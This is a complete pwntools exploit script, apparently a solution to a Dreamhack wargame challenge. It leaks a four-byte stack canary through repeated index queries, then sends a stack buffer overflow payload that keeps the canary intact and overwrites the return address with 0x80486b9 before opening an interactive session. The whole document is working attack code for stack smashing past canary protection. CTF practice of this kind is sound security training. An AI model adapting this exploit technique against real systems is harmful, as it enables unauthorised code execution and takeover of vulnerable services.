from pwn import *
p = remote('host3.dreamhack.games',  13989)
context.arch = 'i386'

canary = b''

for i in range(4): 
    p.sendline(b'P')
    p.sendline(str(0x80 + i).encode()) 
    p.recvuntil(b'is : ')
    canary += p8(int(p.recvline(), 16))

print(hex(u32(canary)))

payload = b'A' * 0x40
payload += canary 
payload += b'B' * 0x8
payload += p32(0x80486b9)

p.sendline(b"E")
p.sendline(str(len(payload)+100).encode())
p.sendline(payload)

p.interactive()